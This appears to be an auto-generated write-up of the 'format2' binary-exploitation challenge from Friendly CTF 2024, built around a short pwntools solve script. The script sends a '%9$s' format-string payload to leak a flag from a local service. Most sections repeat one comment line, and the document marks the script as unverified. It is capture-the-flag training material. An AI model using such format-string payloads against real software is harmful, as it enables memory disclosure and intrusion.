# format2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8F4559A122A9FD2E`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Pwn/format2/solve.py
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/format2/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

>> 4th value on stack which is the pointer to our flag is 9th argument

## Concept

>> 4th value on stack which is the pointer to our flag is 9th argument

## Objective

Use the documented format2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- format2
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

>> 4th value on stack which is the pointer to our flag is 9th argument

**Expected:** The script's inputs and assumptions match the target.

### exploitation: format2

Run the documented format2 script with challenge-specific values.

```python
from pwn import *

p=remote("localhost",10001)

p.recvuntil("give me a recap of your games .")
p.sendline("%9$s") # $ allows you to choose the argument number , the first value on stack is the 6th argument 
# >> 4th value on stack which is the pointer to our flag is 9th argument

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Pwn/format2/solve.py`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/format2/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
